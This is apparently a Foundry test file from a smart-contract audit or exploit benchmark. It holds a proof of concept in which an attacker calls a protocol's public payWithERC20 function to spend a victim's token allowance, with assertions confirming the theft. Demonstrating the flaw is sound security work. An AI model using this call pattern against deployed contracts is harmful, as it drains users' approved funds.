// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_442_L08_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function _setup() private {
        _impact("token_decimals", 18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // normal user setup: tokens + approval so protocol can charge agent creation fees
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
    }

    function exploit() internal override {
        _setup();

        // attacker directly invokes public payWithERC20, spending victim's allowance
        vm.startPrank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);
        vm.stopPrank();

        assertGt(mockToken.balanceOf(attacker), 0, "attacker gained nothing");
        assertEq(mockToken.balanceOf(victim), 500e18, "victim did not lose funds");
    }
}
